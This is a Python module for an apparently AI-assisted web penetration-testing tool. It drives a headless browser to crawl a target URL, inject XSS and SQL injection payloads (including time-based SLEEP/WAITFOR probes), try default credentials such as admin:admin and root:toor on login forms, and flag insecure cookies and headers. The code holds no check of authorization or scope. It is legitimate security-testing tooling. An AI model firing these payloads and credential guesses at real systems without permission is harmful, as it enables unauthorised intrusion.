"""BrowserAgent — Headless browser-based penetration testing.
Uses Playwright (async) for XSS, SQLi, auth bypass, form interaction,
and request interception with structured findings and screenshot evidence."""
from __future__ import annotations

import asyncio
import json
import logging
import os
import time
from pathlib import Path
from typing import Any

from ..providers.base import LLMProvider
from ..tools.runner import ToolRunner

logger = logging.getLogger(__name__)

BROWSER_SYSTEM = """You are a Browser-Based Penetration Testing Specialist. Your job:
1. Analyze browser automation results for security vulnerabilities
2. Identify XSS (reflected, stored, DOM-based), SQLi via form inputs, auth bypass patterns
3. Evaluate cookie/session handling, CSRF protections, and form validation
4. Extract actionable findings with reproduction steps and evidence
5. Score findings using CVSS 4.0

VULNERABILITY CLASSES TO TEST:
- Reflected XSS: URL params reflected in response body without encoding
- Stored XSS: User input persisted and rendered without sanitization
- DOM XSS: JavaScript sinks (innerHTML, document.write, eval) fed by user-controlled sources
- SQL Injection: Error-based, blind, time-based via form fields and URL params
- Auth Bypass: Default credentials, broken access control, session fixation, cookie manipulation
- CSRF: Missing tokens, SameSite flags, origin validation
- Open Redirect: URL params used in redirect locations

OUTPUT FORMAT:
For each finding provide:
- Title: descriptive vulnerability name
- Severity: critical/high/medium/low/info
- URL: exact URL where the issue was found
- Parameter: vulnerable parameter name
- Payload: exact payload used to trigger
- Evidence: response snippet or screenshot path confirming the issue
- Remediation: specific fix recommendation
- CVSS: estimated CVSS 4.0 score with vector string"""


class BrowserAgent:
    """Headless browser pentest agent using Playwright async.
    Tests XSS, SQLi, auth flows, form interactions, and request interception."""

    def __init__(self, provider: LLMProvider, tool_runner: ToolRunner):
        self.provider = provider
        self.tools = tool_runner
        self._playwright = None
        self._browser = None
        self._context = None
        self._page = None

    async def _ensure_playwright(self) -> None:
        """Lazy-initialize Playwright browser instance."""
        if self._browser is not None:
            return
        try:
            from playwright.async_api import async_playwright
            self._playwright = await async_playwright().start()
            self._browser = await self._playwright.chromium.launch(
                headless=True,
                args=[
                    "--no-sandbox",
                    "--disable-setuid-sandbox",
                    "--disable-dev-shm-usage",
                    "--disable-gpu",
                ],
            )
            self._context = await self._browser.new_context(
                viewport={"width": 1920, "height": 1080},
                user_agent=(
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/125.0.0.0 Safari/537.36"
                ),
                java_script_enabled=True,
                ignore_https_errors=True,
            )
            self._page = await self._context.new_page()
            logger.info("Playwright browser initialized")
        except ImportError:
            logger.error("playwright not installed — run: pip install playwright && playwright install chromium")
            raise

    async def _take_screenshot(self, page, name: str, output_dir: str) -> str | None:
        """Save a screenshot and return its path."""
        try:
            ss_dir = Path(output_dir) / "screenshots"
            ss_dir.mkdir(parents=True, exist_ok=True)
            path = ss_dir / f"{name}_{int(time.time())}.png"
            await page.screenshot(path=str(path), full_page=False)
            return str(path)
        except Exception as e:
            logger.warning("screenshot failed: %s", e)
            return None

    async def _close(self) -> None:
        """Clean up browser resources."""
        try:
            if self._browser:
                await self._browser.close()
            if self._playwright:
                await self._playwright.stop()
        except Exception:
            pass
        self._browser = None
        self._playwright = None

    # ── Core Methods ────────────────────────────────────────────────

    async def crawl(self, target: str, session_id: str,
                    max_depth: int = 3) -> dict[str, Any]:
        """Crawl target website, discover pages, forms, and endpoints."""
        await self._ensure_playwright()
        output_dir = f"/tmp/penkimi/{session_id}"
        Path(output_dir).mkdir(parents=True, exist_ok=True)

        visited = set()
        urls = []
        forms = []
        links = []
        findings = []

        queue = [(target, 0)]
        page = await self._context.new_page()

        while queue and len(visited) < 100:
            url, depth = queue.pop(0)
            if url in visited or depth > max_depth:
                continue
            visited.add(url)
            urls.append(url)

            try:
                resp = await page.goto(url, wait_until="domcontentloaded", timeout=15000)
                if resp is None:
                    continue

                # Collect response headers for analysis
                headers = dict(resp.headers) if resp.headers else {}
                security_headers = {
                    k: v for k, v in headers.items()
                    if k.lower().startswith(("x-frame", "x-content", "strict-transport",
                                             "content-security-policy", "x-xss"))
                }
                missing_headers = []
                expected = ["strict-transport-security", "x-content-type-options",
                            "x-frame-options", "content-security-policy"]
                for h in expected:
                    if not any(h.lower() == k.lower() for k in security_headers):
                        missing_headers.append(h)

                if missing_headers:
                    findings.append({
                        "severity": "low",
                        "title": f"Missing Security Headers on {url}",
                        "description": f"Missing headers: {', '.join(missing_headers)}",
                        "url": url,
                        "phase": "browser-crawl",
                        "tool": "playwright",
                    })

                # Extract forms
                page_forms = await page.evaluate("""() => {
                    const forms = [];
                    document.querySelectorAll('form').forEach(f => {
                        const inputs = [];
                        f.querySelectorAll('input, textarea, select').forEach(i => {
                            inputs.push({
                                name: i.name || i.id || '',
                                type: i.type || 'text',
                                value: i.value || '',
                                id: i.id || '',
                            });
                        });
                        forms.push({
                            action: f.action || '',
                            method: (f.method || 'GET').toUpperCase(),
                            inputs: inputs,
                        });
                    });
                    return forms;
                }""")
                for f in page_forms:
                    forms.append({"url": url, **f})

                # Extract links for further crawling
                page_links = await page.evaluate("""() => {
                    return Array.from(document.querySelectorAll('a[href]'))
                        .map(a => a.href)
                        .filter(h => h.startsWith('http'));
                }""")
                for link in page_links:
                    if link not in visited:
                        queue.append((link, depth + 1))
                        links.append(link)

            except Exception as e:
                logger.warning("crawl error on %s: %s", url, e)
                continue

        screenshot = await self._take_screenshot(page, "crawl_overview", output_dir)
        await page.close()

        return {
            "urls": list(set(urls)),
            "forms": forms,
            "links_count": len(set(links)),
            "findings": findings,
            "screenshot": screenshot,
        }

    async def test_xss(self, target: str, session_id: str) -> dict[str, Any]:
        """Test for reflected, stored, and DOM-based XSS vulnerabilities."""
        await self._ensure_playwright()
        output_dir = f"/tmp/penkimi/{session_id}"
        Path(output_dir).mkdir(parents=True, exist_ok=True)

        page = await self._context.new_page()
        findings = []

        # Standard XSS payloads — non-destructive canary tokens
        xss_payloads = [
            '<img src=x onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            '<script>alert("xss")</script>',
            '"><script>alert(document.domain)</script>',
            "'-alert(1)-'",
            "{{7*7}}",  # SSTI probe
            "<iframe src='javascript:alert(1)'>",
            '<details open ontoggle=alert(1)>',
            "javascript:alert(1)",  # href-based
            '<body onload=alert(1)>',
        ]

        marker = "xss_canary_" + session_id[:8]

        try:
            # Navigate to target
            await page.goto(target, wait_until="domcontentloaded", timeout=15000)

            # Get all input points (URL params, forms)
            input_points = await page.evaluate("""() => {
                const points = [];
                // URL params
                const params = new URLSearchParams(window.location.search);
                params.forEach((v, k) => points.push({type: 'param', name: k, value: v}));
                // Form inputs
                document.querySelectorAll('input[type="text"], textarea').forEach(i => {
                    points.push({type: 'form', name: i.name || i.id, id: i.id});
                });
                // Links with parameters
                document.querySelectorAll('a[href*="?"]').forEach(a => {
                    const url = new URL(a.href);
                    url.searchParams.forEach((v, k) => {
                        points.push({type: 'link', name: k, value: v, href: a.href});
                    });
                });
                return points;
            }""")

            for payload in xss_payloads:
                for point in input_points[:10]:  # Limit per payload
                    test_value = payload + marker
                    try:
                        if point["type"] == "param":
                            # Construct test URL with payload in parameter
                            test_url = target.split("?")[0] + f"?{point['name']}={test_value}"
                            resp = await page.goto(test_url, wait_until="domcontentloaded", timeout=10000)
                            body = await page.content()
                            if marker in body:
                                # Check if payload was reflected unescaped
                                if payload in body:
                                    ss = await self._take_screenshot(page, f"xss_reflected_{point['name']}", output_dir)
                                    findings.append({
                                        "severity": "high",
                                        "title": f"Reflected XSS in parameter '{point['name']}'",
                                        "url": test_url,
                                        "parameter": point["name"],
                                        "payload": payload,
                                        "evidence": f"Payload reflected unescaped in response body",
                                        "phase": "browser-xss",
                                        "tool": "playwright",
                                        "screenshot": ss,
                                        "remediation": "HTML-encode all user input before rendering. Implement CSP headers.",
                                    })

                        elif point["type"] == "form":
                            # Fill form input with payload
                            selector = f'input[name="{point["name"]}"]' if point["name"] else f'#{point["id"]}'
                            try:
                                await page.fill(selector, test_value, timeout=3000)
                                await page.press(selector, "Enter")
                                await page.wait_for_load_state("domcontentloaded", timeout=5000)
                                body = await page.content()
                                if marker in body and payload in body:
                                    ss = await self._take_screenshot(page, f"xss_form_{point['name']}", output_dir)
                                    findings.append({
                                        "severity": "high",
                                        "title": f"Reflected/Stored XSS in form field '{point['name']}'",
                                        "url": page.url,
                                        "parameter": point["name"],
                                        "payload": payload,
                                        "evidence": "Payload reflected in response after form submission",
                                        "phase": "browser-xss",
                                        "tool": "playwright",
                                        "screenshot": ss,
                                        "remediation": "Sanitize and encode all form input before rendering.",
                                    })
                            except Exception:
                                pass

                    except Exception as e:
                        logger.debug("XSS test error: %s", e)
                        continue

            # DOM XSS check — inject marker via URL and look for sinks
            for param_name in ["q", "search", "query", "name", "value", "input", "redirect", "url"]:
                dom_test_url = target.split("?")[0] + f"?{param_name}={marker}"
                try:
                    await page.goto(dom_test_url, wait_until="networkidle", timeout=10000)
                    # Check if marker appears in DOM-processed content
                    dom_result = await page.evaluate(f"""() => {{
                        const body = document.body.innerHTML;
                        return body.includes('{marker}');
                    }}""")
                    if dom_result:
                        ss = await self._take_screenshot(page, f"dom_xss_{param_name}", output_dir)
                        findings.append({
                            "severity": "medium",
                            "title": f"Potential DOM XSS via parameter '{param_name}'",
                            "url": dom_test_url,
                            "parameter": param_name,
                            "payload": marker,
                            "evidence": "User input reflected in DOM without visible encoding",
                            "phase": "browser-xss",
                            "tool": "playwright",
                            "screenshot": ss,
                            "remediation": "Use textContent instead of innerHTML. Audit JS sinks.",
                        })
                except Exception:
                    continue

        except Exception as e:
            logger.error("XSS testing error: %s", e)
        finally:
            await page.close()

        # AI analysis of findings
        if findings:
            analysis = await self.provider.structured_chat(
                messages=[{"role": "user", "content": (
                    f"Analyze these XSS findings from browser testing of {target}:\n\n"
                    + json.dumps(findings[:10], indent=2, default=str)
                )}],
                system_prompt=BROWSER_SYSTEM,
            )
        else:
            analysis = "No XSS vulnerabilities confirmed via browser testing."

        return {
            "findings": findings,
            "analysis": analysis,
            "payloads_tested": len(xss_payloads),
        }

    async def test_sqli(self, target: str, session_id: str) -> dict[str, Any]:
        """Test for SQL injection via form inputs and URL parameters."""
        await self._ensure_playwright()
        output_dir = f"/tmp/penkimi/{session_id}"
        Path(output_dir).mkdir(parents=True, exist_ok=True)

        page = await self._context.new_page()
        findings = []

        # SQLi payloads — focused on detection, not exploitation
        sqli_payloads = [
            {"payload": "'", "marker": "sql_error", "detect": ["sql", "mysql", "syntax", "error", "warning", "query", "exception", "stack trace"]},
            {"payload": "' OR '1'='1", "marker": "auth_bypass", "detect": ["welcome", "dashboard", "admin", "logged in", "profile"]},
            {"payload": "' OR 1=1--", "marker": "comment_bypass", "detect": ["welcome", "dashboard", "admin", "logged in"]},
            {"payload": "1' AND SLEEP(5)--", "marker": "time_based", "detect": [], "timing": True},
            {"payload": "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", "marker": "blind_time", "detect": [], "timing": True},
            {"payload": "'; WAITFOR DELAY '0:0:5'--", "marker": "mssql_time", "detect": [], "timing": True},
            {"payload": "' UNION SELECT NULL--", "marker": "union_select", "detect": ["column", "union", "select", "different number"]},
            {"payload": "1' AND '1'='1", "marker": "boolean_true", "detect": []},
            {"payload": "1' AND '1'='2", "marker": "boolean_false", "detect": []},
        ]

        try:
            await page.goto(target, wait_until="domcontentloaded", timeout=15000)

            # Collect all injectable points
            inject_points = await page.evaluate("""() => {
                const points = [];
                const params = new URLSearchParams(window.location.search);
                params.forEach((v, k) => points.push({type: 'param', name: k, value: v}));
                document.querySelectorAll('input[type="text"], input[type="password"], input[type="email"], textarea').forEach(i => {
                    points.push({type: 'form', name: i.name || i.id, id: i.id});
                });
                return points;
            }""")

            for sqli in sqli_payloads:
                for point in inject_points[:8]:
                    try:
                        if point["type"] == "param":
                            test_url = target.split("?")[0] + f"?{point['name']}={sqli['payload']}"
                            t0 = time.time()
                            resp = await page.goto(test_url, wait_until="domcontentloaded", timeout=15000)
                            elapsed = time.time() - t0
                            body = await page.content()
                            body_text = await page.inner_text("body")

                            # Check for SQL error messages
                            error_found = False
                            for err_term in sqli["detect"]:
                                if err_term.lower() in body_text.lower():
                                    error_found = True
                                    break

                            if error_found:
                                findings.append({
                                    "severity": "critical",
                                    "title": f"SQL Injection in parameter '{point['name']}'",
                                    "url": test_url,
                                    "parameter": point["name"],
                                    "payload": sqli["payload"],
                                    "evidence": f"SQL error message detected in response",
                                    "phase": "browser-sqli",
                                    "tool": "playwright",
                                    "remediation": "Use parameterized queries/prepared statements. Never concatenate user input into SQL.",
                                })

                            # Time-based detection
                            if sqli.get("timing") and elapsed > 4.5:
                                findings.append({
                                    "severity": "critical",
                                    "title": f"Blind SQL Injection (time-based) in '{point['name']}'",
                                    "url": test_url,
                                    "parameter": point["name"],
                                    "payload": sqli["payload"],
                                    "evidence": f"Response delayed {elapsed:.1f}s (expected <1s baseline)",
                                    "phase": "browser-sqli",
                                    "tool": "playwright",
                                    "remediation": "Use parameterized queries. Implement WAF rules for time-based payloads.",
                                })

                            # Boolean-based: compare true vs false responses
                            if sqli["marker"] in ("boolean_true", "boolean_false"):
                                # This is handled by comparing bodies between true/false variants
                                pass

                        elif point["type"] == "form":
                            selector = f'input[name="{point["name"]}"]' if point["name"] else f'#{point["id"]}'
                            try:
                                t0 = time.time()
                                await page.fill(selector, sqli["payload"], timeout=3000)
                                await page.press(selector, "Enter")
                                await page.wait_for_load_state("domcontentloaded", timeout=10000)
                                elapsed = time.time() - t0
                                body_text = await page.inner_text("body")

                                error_found = any(err.lower() in body_text.lower() for err in sqli["detect"])
                                if error_found:
                                    findings.append({
                                        "severity": "critical",
                                        "title": f"SQL Injection via form field '{point['name']}'",
                                        "url": page.url,
                                        "parameter": point["name"],
                                        "payload": sqli["payload"],
                                        "evidence": f"SQL error in response after form submission",
                                        "phase": "browser-sqli",
                                        "tool": "playwright",
                                        "remediation": "Use parameterized queries/prepared statements.",
                                    })
                            except Exception:
                                pass

                    except Exception as e:
                        logger.debug("SQLi test error: %s", e)
                        continue

            # Boolean-based differential detection
            for point in inject_points[:5]:
                if point["type"] != "param":
                    continue
                try:
                    true_url = target.split("?")[0] + f"?{point['name']}=1' AND '1'='1"
                    false_url = target.split("?")[0] + f"?{point['name']}=1' AND '1'='2"

                    await page.goto(true_url, wait_until="domcontentloaded", timeout=8000)
                    true_body = await page.inner_text("body")
                    await page.goto(false_url, wait_until="domcontentloaded", timeout=8000)
                    false_body = await page.inner_text("body")

                    # If responses differ significantly, potential boolean-based SQLi
                    if len(true_body) != len(false_body) and abs(len(true_body) - len(false_body)) > 50:
                        findings.append({
                            "severity": "high",
                            "title": f"Boolean-based Blind SQLi in '{point['name']}'",
                            "url": target,
                            "parameter": point["name"],
                            "payload": "boolean differential (true vs false)",
                            "evidence": f"Response length differs: true={len(true_body)} chars vs false={len(false_body)} chars",
                            "phase": "browser-sqli",
                            "tool": "playwright",
                            "remediation": "Use parameterized queries. Validate and sanitize all input.",
                        })
                except Exception:
                    continue

        except Exception as e:
            logger.error("SQLi testing error: %s", e)
        finally:
            await page.close()

        # AI analysis
        if findings:
            analysis = await self.provider.structured_chat(
                messages=[{"role": "user", "content": (
                    f"Analyze SQL injection findings for {target}:\n\n"
                    + json.dumps(findings[:10], indent=2, default=str)
                )}],
                system_prompt=BROWSER_SYSTEM,
            )
        else:
            analysis = "No SQL injection vulnerabilities confirmed via browser testing."

        return {
            "findings": findings,
            "analysis": analysis,
            "payloads_tested": len(sqli_payloads),
        }

    async def test_auth_flows(self, target: str, session_id: str,
                              credentials: list[dict[str, str]] | None = None) -> dict[str, Any]:
        """Test authentication flows: default creds, session handling, MFA bypass."""
        await self._ensure_playwright()
        output_dir = f"/tmp/penkimi/{session_id}"
        Path(output_dir).mkdir(parents=True, exist_ok=True)

        page = await self._context.new_page()
        findings = []

        # Common default credential pairs
        default_creds = credentials or [
            {"username": "admin", "password": "admin"},
            {"username": "admin", "password": "password"},
            {"username": "admin", "password": "admin123"},
            {"username": "admin", "password": "123456"},
            {"username": "root", "password": "root"},
            {"username": "root", "password": "toor"},
            {"username": "admin", "password": ""},
            {"username": "test", "password": "test"},
            {"username": "user", "password": "user"},
            {"username": "guest", "password": "guest"},
        ]

        try:
            await page.goto(target, wait_until="domcontentloaded", timeout=15000)
            ss = await self._take_screenshot(page, "auth_landing", output_dir)

            # Find login forms
            login_forms = await page.evaluate("""() => {
                const forms = [];
                document.querySelectorAll('form').forEach(f => {
                    const action = f.action || '';
                    const method = (f.method || 'POST').toUpperCase();
                    const inputs = Array.from(f.querySelectorAll('input')).map(i => ({
                        name: i.name, type: i.type, id: i.id,
                    }));
                    const has_password = inputs.some(i => i.type === 'password');
                    if (has_password) {
                        forms.push({action, method, inputs});
                    }
                });
                return forms;
            }""")

            if not login_forms:
                findings.append({
                    "severity": "info",
                    "title": "No login form detected on target page",
                    "url": target,
                    "evidence": "No password-type input fields found",
                    "phase": "browser-auth",
                    "tool": "playwright",
                })

            for form in login_forms:
                # Test default credentials
                for cred in default_creds[:5]:
                    try:
                        # Navigate fresh for each attempt
                        await page.goto(target, wait_until="domcontentloaded", timeout=10000)

                        # Try to fill username field
                        user_field = None
                        pass_field = None
                        for inp in form["inputs"]:
                            if inp["type"] in ("text", "email"):
                                user_field = inp
                            elif inp["type"] == "password":
                                pass_field = inp

                        if user_field and pass_field:
                            user_sel = f'input[name="{user_field["name"]}"]' if user_field["name"] else f'#{user_field["id"]}'
                            pass_sel = f'input[name="{pass_field["name"]}"]' if pass_field["name"] else f'#{pass_field["id"]}'

                            await page.fill(user_sel, cred["username"], timeout=3000)
                            await page.fill(pass_sel, cred["password"], timeout=3000)

                            # Submit form
                            submit_btn = await page.query_selector('button[type="submit"], input[type="submit"]')
                            if submit_btn:
                                await submit_btn.click()
                            else:
                                await page.press(pass_sel, "Enter")

                            await page.wait_for_load_state("domcontentloaded", timeout=8000)
                            new_url = page.url

                            # Check if we got past login
                            body_text = await page.inner_text("body")
                            login_indicators = ["dashboard", "welcome", "logout", "profile", "settings", "admin"]
                            logged_in = any(ind in body_text.lower() for ind in login_indicators)
                            still_login = any(ind in body_text.lower() for ind in ["sign in", "log in", "login", "username", "password"])

                            if logged_in and not still_login:
                                ss = await self._take_screenshot(page, "auth_bypass_success", output_dir)
                                findings.append({
                                    "severity": "critical",
                                    "title": f"Default Credentials: {cred['username']}:{cred['password']}",
                                    "url": new_url,
                                    "parameter": "login form",
                                    "payload": f"{cred['username']}:{cred['password']}",
                                    "evidence": f"Successfully authenticated with default credentials. Redirected to {new_url}",
                                    "phase": "browser-auth",
                                    "tool": "playwright",
                                    "screenshot": ss,
                                    "remediation": "Change all default credentials. Implement account lockout after failed attempts.",
                                })
                                break  # Found valid creds, no need to test more

                    except Exception as e:
                        logger.debug("Auth test error: %s", e)
                        continue

            # Session security checks
            cookies = await self._context.cookies()
            for cookie in cookies:
                issues = []
                if not cookie.get("secure"):
                    issues.append("missing Secure flag")
                if not cookie.get("httpOnly"):
                    issues.append("missing HttpOnly flag")
                if cookie.get("sameSite") not in ("Strict", "Lax"):
                    issues.append(f"SameSite={cookie.get('sameSite', 'None')}")

                if issues:
                    findings.append({
                        "severity": "medium" if cookie["name"].lower() in ("session", "sid", "token", "jwt") else "low",
                        "title": f"Insecure Cookie: {cookie['name']}",
                        "url": cookie.get("domain", target),
                        "parameter": cookie["name"],
                        "evidence": f"Issues: {', '.join(issues)}",
                        "phase": "browser-auth",
                        "tool": "playwright",
                        "remediation": f"Set Secure, HttpOnly, and SameSite=Strict on cookie '{cookie['name']}'.",
                    })

        except Exception as e:
            logger.error("Auth testing error: %s", e)
        finally:
            await page.close()

        if findings:
            analysis = await self.provider.structured_chat(
                messages=[{"role": "user", "content": (
                    f"Analyze authentication findings for {target}:\n\n"
                    + json.dumps(findings[:10], indent=2, default=str)
                )}],
                system_prompt=BROWSER_SYSTEM,
            )
        else:
            analysis = "No authentication vulnerabilities found via browser testing."

        return {
            "findings": findings,
            "analysis": analysis,
            "cookies_tested": len(cookies) if 'cookies' in dir() else 0,
        }

    async def intercept_requests(self, target: str, session_id: str) -> dict[str, Any]:
        """Intercept and analyze browser requests for security issues."""
        await self._ensure_playwright()
        output_dir = f"/tmp/penkimi/{session_id}"
        Path(output_dir).mkdir(parents=True, exist_ok=True)

        page = await self._context.new_page()
        findings = []
        intercepted_requests = []

        # Set up request interception
        async def on_request(request):
            entry = {
                "url": request.url,
                "method": request.method,
                "headers": dict(request.headers),
                "post_data": request.post_data,
            }
            intercepted_requests.append(entry)

            # Check for sensitive data in POST requests
            if request.post_data:
                sensitive_patterns = ["password", "token", "secret", "apikey", "api_key", "authorization"]
                for pattern in sensitive_patterns:
                    if pattern.lower() in request.post_data.lower():
                        findings.append({
                            "severity": "medium",
                            "title": f"Sensitive data in request body: {pattern}",
                            "url": request.url,
                            "parameter": request.method,
                            "evidence": f"POST body contains '{pattern}' in plaintext",
                            "phase": "browser-intercept",
                            "tool": "playwright",
                            "remediation": "Ensure all sensitive data is transmitted over HTTPS. Consider using TLS client certificates.",
                        })

            # Check for missing HTTPS
            if request.url.startswith("http://"):
                findings.append({
                    "severity": "medium",
                    "title": f"HTTP request (no TLS): {request.url[:100]}",
                    "url": request.url,
                    "evidence": "Request sent over plaintext HTTP",
                    "phase": "browser-intercept",
                    "tool": "playwright",
                    "remediation": "Enforce HTTPS for all requests. Implement HSTS headers.",
                })

        async def on_response(response):
            # Check for missing security headers
            headers = response.headers
            security_headers = {
                "strict-transport-security": None,
                "x-content-type-options": None,
                "x-frame-options": None,
                "content-security-policy": None,
            }
            for sh in security_headers:
                if sh in headers:
                    security_headers[sh] = headers[sh]
                else:
                    missing = sh
                    findings.append({
                        "severity": "low",
                        "title": f"Missing security header: {sh}",
                        "url": response.url,
                        "evidence": f"Response lacks {sh} header",
                        "phase": "browser-intercept",
                        "tool": "playwright",
                        "remediation": f"Add {sh} header to all responses.",
                    })

            # Check for verbose error messages
            if response.status >= 400:
                try:
                    body = await response.text()
                    error_indicators = ["stack trace", "traceback", "exception", "debug", "sql", "mysql"]
                    for indicator in error_indicators:
                        if indicator.lower() in body.lower():
                            findings.append({
                                "severity": "low",
                                "title": f"Verbose error response ({response.status})",
                                "url": response.url,
                                "evidence": f"Error response contains '{indicator}' — potential information disclosure",
                                "phase": "browser-intercept",
                                "tool": "playwright",
                                "remediation": "Use custom error pages. Disable debug mode in production.",
                            })
                            break
                except Exception:
                    pass

        page.on("request", on_request)
        page.on("response", on_response)

        try:
            await page.goto(target, wait_until="networkidle", timeout=20000)

            # Interact with page to trigger more requests
            await page.evaluate("""() => {
                // Trigger all link clicks to capture full request flow
                document.querySelectorAll('a[href]').forEach(a => {
                    if (a.href && !a.href.startsWith('javascript:')) {
                        // Don't actually navigate, just log the intention
                    }
                });
            }""")

            # Check for mixed content
            mixed_content = await page.evaluate("""() => {
                const results = [];
                document.querySelectorAll('img[src], script[src], link[href], iframe[src]').forEach(el => {
                    const src = el.src || el.href || '';
                    if (src.startsWith('http://')) {
                        results.push({tag: el.tagName, src: src});
                    }
                });
                return results;
            }""")

            for mc in mixed_content:
                findings.append({
                    "severity": "medium",
                    "title": f"Mixed content: {mc['tag']} loading from HTTP",
                    "url": target,
                    "evidence": f"<{mc['tag']}> src={mc['src']}",
                    "phase": "browser-intercept",
                    "tool": "playwright",
                    "remediation": "Update all resource URLs to use HTTPS.",
                })

            ss = await self._take_screenshot(page, "intercept_overview", output_dir)

        except Exception as e:
            logger.error("Request interception error: %s", e)
        finally:
            await page.close()

        return {
            "findings": findings,
            "intercepted_requests": len(intercepted_requests),
            "screenshots": [ss] if 'ss' in dir() and ss else [],
        }

    # ── Main Runner ─────────────────────────────────────────────────

    async def run(self, target: str, session_id: str,
                  tests: list[str] | None = None, **kwargs) -> dict[str, Any]:
        """Run browser-based pentest suite against target.

        Args:
            target: URL to test (e.g. https://example.com)
            session_id: Unique session identifier
            tests: List of tests to run. Options: crawl, xss, sqli, auth, intercept
                   Defaults to all tests.
        """
        logger.info("browser_agent start: %s session=%s", target, session_id)
        all_findings = []
        results = {}

        try:
            active_tests = tests or ["crawl", "xss", "sqli", "auth", "intercept"]

            if "crawl" in active_tests:
                crawl_result = await self.crawl(target, session_id)
                all_findings.extend(crawl_result.get("findings", []))
                results["crawl"] = {
                    "urls_found": len(crawl_result.get("urls", [])),
                    "forms_found": len(crawl_result.get("forms", [])),
                }

            if "xss" in active_tests:
                xss_result = await self.test_xss(target, session_id)
                all_findings.extend(xss_result.get("findings", []))
                results["xss"] = {
                    "findings_count": len(xss_result.get("findings", [])),
                    "payloads_tested": xss_result.get("payloads_tested", 0),
                }

            if "sqli" in active_tests:
                sqli_result = await self.test_sqli(target, session_id)
                all_findings.extend(sqli_result.get("findings", []))
                results["sqli"] = {
                    "findings_count": len(sqli_result.get("findings", [])),
                    "payloads_tested": sqli_result.get("payloads_tested", 0),
                }

            if "auth" in active_tests:
                auth_result = await self.test_auth_flows(target, session_id)
                all_findings.extend(auth_result.get("findings", []))
                results["auth"] = {
                    "findings_count": len(auth_result.get("findings", [])),
                }

            if "intercept" in active_tests:
                intercept_result = await self.intercept_requests(target, session_id)
                all_findings.extend(intercept_result.get("findings", []))
                results["intercept"] = {
                    "findings_count": len(intercept_result.get("findings", [])),
                    "requests_captured": intercept_result.get("intercepted_requests", 0),
                }

        except Exception as e:
            logger.error("browser_agent error: %s", e)
            results["error"] = str(e)
        finally:
            await self._close()

        # Prioritize and synthesize
        severity_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
        all_findings.sort(key=lambda f: severity_order.get(f.get("severity", "info"), 5))

        summary = await self.provider.structured_chat(
            messages=[{"role": "user", "content": (
                f"Synthesize browser-based pentest findings for {target}.\n"
                f"Total findings: {len(all_findings)}\n"
                f"Tests run: {', '.join(active_tests)}\n\n"
                + "\n".join(
                    f"[{f.get('severity', 'info').upper()}] {f.get('title', 'N/A')}"
                    for f in all_findings[:20]
                )
            )}],
            system_prompt=BROWSER_SYSTEM,
        )

        return {
            "agent": "browser",
            "findings": all_findings,
            "assets": [],
            "summary": summary,
            "test_results": results,
            "next_phase": "api-testing",
        }
